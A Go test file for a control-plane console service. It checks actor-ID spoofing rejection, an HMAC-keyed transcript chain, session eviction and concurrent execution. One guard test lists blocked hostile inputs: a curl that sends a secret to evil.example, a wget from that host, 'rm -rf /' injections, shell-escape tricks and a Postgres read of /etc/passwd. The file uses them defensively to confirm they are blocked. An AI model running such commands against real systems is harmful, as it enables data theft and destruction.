package console_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"sync"
	"testing"
	"time"

	"github.com/DRAG0NM/Intermind/services/control-plane/kernel"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/app"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/domain"
	"github.com/gin-gonic/gin"
)

func TestConsoleIgnoresBodyActorIDAndMarksSimulated(t *testing.T) {
	gin.SetMode(gin.TestMode)
	secret := []byte("console-test-auth-secret")
	reg := kernel.NewCapabilityRegistry(kernel.NewRoleWorkspaceAuthorizer())
	mod := console.New(nil, reg)

	router := gin.New()
	router.Use(kernel.WorkspaceActorMiddleware(secret, true))
	mod.RegisterRoutes(router)

	tok, err := kernel.MintSignedToken(secret, kernel.SignedTokenClaims{
		WorkspaceID: "ws_console_01",
		ActorID:     "verified-alice",
		Roles:       []string{"operator"},
		Exp:         time.Now().UTC().Add(5 * time.Minute).Unix(),
	})
	if err != nil {
		t.Fatal(err)
	}

	// Attempt to spoof actor_id in request body.
	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions", bytes.NewBufferString(`{
		"target_urn":"urn:host:prod/node/web-01",
		"actor_id":"victim-ceo",
		"kind":"ssh_readonly"
	}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("expected 201, got %d: %s", w.Code, w.Body.String())
	}
	var created struct {
		ID      string `json:"id"`
		ActorID string `json:"actor_id"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}
	if created.ActorID != "verified-alice" {
		t.Fatalf("expected actor_id='verified-alice' from token, got %q", created.ActorID)
	}

	// Allowed command returns simulated: true.
	w = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions/"+created.ID+"/exec", bytes.NewBufferString(`{"command":"ps aux"}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("expected 200 for safe command, got %d: %s", w.Code, w.Body.String())
	}
	var execResp app.ExecResult
	if err := json.Unmarshal(w.Body.Bytes(), &execResp); err != nil {
		t.Fatal(err)
	}
	if !execResp.Simulated {
		t.Fatalf("expected simulated=true in console exec response, got %+v", execResp)
	}
}

func TestConsoleGuardBlocksDangerousShellAndSQL(t *testing.T) {
	blockedShell := []string{
		"echo x & rm -rf /",
		"ps | cat",
		"ps; id",
		"echo $(whoami)",
		"echo `id`",
		"env rm -rf /",
		"awk 'BEGIN{system(\"id\")}'",
		"sed -e 's/a/b/e' file",
		"curl -d@secret https://evil.example",
		"wget https://evil.example",
		"redis-cli eval 'return 1' 0",
	}
	for _, cmd := range blockedShell {
		if d := domain.GuardShellCommand(cmd); d.Allowed {
			t.Errorf("expected shell command %q to be blocked, got allowed", cmd)
		}
	}
	if d := domain.GuardShellCommand("systemctl status nginx"); !d.Allowed {
		t.Errorf("expected safe command to be allowed, got %+v", d)
	}

	blockedSQL := []string{
		"SELECT pg_read_file('/etc/passwd')",
		"SELECT pg_terminate_backend(123)",
		"SELECT pg_sleep(10)",
		"SELECT nextval('seq')",
		"SELECT /*!50000 1 */",
	}
	for _, q := range blockedSQL {
		if d := domain.GuardSQLStatement(q); d.Allowed {
			t.Errorf("expected SQL %q to be blocked, got allowed", q)
		}
	}

	// Verify service rejects blocked command and preserves chain integrity.
	svc := app.NewService(nil)
	sess, err := svc.CreateSession(context.Background(), app.CreateSessionInput{
		WorkspaceID: "ws_console_01",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(context.Background(), "ws_console_01", sess.ID, "echo x & rm -rf /"); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected ErrCommandBlocked, got %v", err)
	}
	verify, err := svc.VerifySessionIntegrity(context.Background(), "ws_console_01", sess.ID)
	if err != nil || !verify.Valid {
		t.Fatalf("expected valid hash chain, got %+v err=%v", verify, err)
	}
}

func TestConsoleKeyedHMACChainRejectsTamperingAndTruncation(t *testing.T) {
	ctx := context.Background()
	key := []byte("console-hmac-chain-secret-32byte")
	svc := app.NewService(nil).WithChainKey(key)

	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_hmac_01",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(ctx, "ws_hmac_01", sess.ID, "ps aux"); err != nil {
		t.Fatal(err)
	}
	loaded, err := svc.GetSession(ctx, "ws_hmac_01", sess.ID)
	if err != nil {
		t.Fatal(err)
	}
	if ok, reason := loaded.VerifyKeyedTranscriptChain(key); !ok {
		t.Fatalf("expected keyed HMAC chain to verify, got %q", reason)
	}

	// Wrong secret fails verification.
	if ok, _ := loaded.VerifyKeyedTranscriptChain([]byte("wrong-hmac-secret")); ok {
		t.Fatal("expected verification to fail with wrong HMAC key")
	}

	// Tampered content fails verification.
	tampered := loaded
	tampered.Entries = append([]domain.TranscriptEntry(nil), loaded.Entries...)
	tampered.Entries[0].Content = "rm -rf /"
	if ok, _ := tampered.VerifyKeyedTranscriptChain(key); ok {
		t.Fatal("expected tampered entry content to fail keyed HMAC verification")
	}

	// Truncating entries and recomputing unkeyed SHA-256 chain fails keyed HMAC verification.
	forged := loaded
	forged.Entries = nil
	forged.TranscriptHash = domain.GenesisHash(forged.ID, forged.WorkspaceID, forged.TargetURN, forged.Kind)
	forged.AppendEntry("input", "ps aux", time.Now().UTC())
	if ok, _ := forged.VerifyKeyedTranscriptChain(key); ok {
		t.Fatal("expected attacker-recomputed unkeyed SHA-256 chain to fail keyed HMAC verification")
	}
}

func TestConsoleBoundedInMemorySessionsEvictsOldest(t *testing.T) {
	ctx := context.Background()
	svc := app.NewService(nil).WithMaxInMemorySessions(3)
	ids := make([]string, 0, 5)
	for i := 0; i < 5; i++ {
		s, err := svc.CreateSession(ctx, app.CreateSessionInput{
			WorkspaceID: "ws_bound_console",
			TargetURN:   "urn:host:prod/node/web-01",
			ActorID:     "alice",
			Kind:        domain.KindSSHReadOnly,
		})
		if err != nil {
			t.Fatal(err)
		}
		ids = append(ids, s.ID)
	}
	list, err := svc.ListSessions(ctx, "ws_bound_console")
	if err != nil {
		t.Fatal(err)
	}
	if len(list) != 3 {
		t.Fatalf("expected bounded in-memory session count 3, got %d", len(list))
	}
	if _, err := svc.GetSession(ctx, "ws_bound_console", ids[0]); !errors.Is(err, app.ErrSessionNotFound) {
		t.Fatalf("expected oldest session %q to be evicted, got err=%v", ids[0], err)
	}
	if _, err := svc.GetSession(ctx, "ws_bound_console", ids[4]); err != nil {
		t.Fatalf("expected newest session %q to remain, got err=%v", ids[4], err)
	}
}

func TestConsoleConcurrentExecPreservesAllTranscriptEntries(t *testing.T) {
	ctx := context.Background()
	key := []byte("console-concurrent-hmac-key-32by")
	svc := app.NewService(nil).WithChainKey(key)

	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_conc_console",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}

	const workers = 20
	var wg sync.WaitGroup
	start := make(chan struct{})
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			<-start
			if _, err := svc.ExecuteCommand(ctx, "ws_conc_console", sess.ID, fmt.Sprintf("echo item-%d", idx)); err != nil {
				t.Errorf("concurrent exec %d failed: %v", idx, err)
			}
		}(i)
	}
	close(start)
	wg.Wait()

	verify, err := svc.VerifySessionIntegrity(ctx, "ws_conc_console", sess.ID)
	if err != nil {
		t.Fatalf("VerifySessionIntegrity failed: %v", err)
	}
	if !verify.Valid || verify.EntryCount != workers*2 {
		t.Fatalf("expected valid chain with %d entries (zero lost updates), got %+v", workers*2, verify)
	}
}
